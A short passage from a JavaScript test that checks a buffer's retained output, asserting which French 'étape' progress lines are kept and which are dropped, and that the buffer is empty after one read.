  const kept = new TextDecoder().decode(held.take());
  expect(kept.startsWith("étape")).toBe(true);
  expect(kept.endsWith("étape 9 terminée\r\n")).toBe(true);
  expect(kept).not.toContain("étape 5");
  expect(held.take()).toBeUndefined();
});
